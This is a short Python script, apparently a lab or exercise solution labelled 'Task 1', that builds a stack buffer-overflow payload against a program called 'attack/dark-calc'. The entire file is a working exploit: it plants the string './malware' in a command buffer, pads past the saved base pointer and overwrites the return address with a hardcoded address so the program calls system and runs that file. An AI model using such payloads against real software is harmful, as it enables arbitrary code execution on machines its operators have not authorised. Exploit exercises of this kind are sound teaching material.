#!/usr/bin/env python3
"""Task 1: build the payload for attack/dark-calc.

Overflow the buffer, then return straight into eval's call to system with
command_buf = "./malware" (strcpy stops at the NUL, the rest still lands on
the stack).
"""
import sys

payload = b""
payload += b"./malware\x00"                  # -> command_buf via strcpy
payload += b"A" * (0x10 - len(payload))      # pad up to the saved rbp
payload += b"B" * 8                          # saved rbp
payload += (0x401A6B).to_bytes(8, "little")  # mov edi, command_buf; call system
payload += b"\n"

sys.stdout.buffer.write(payload)
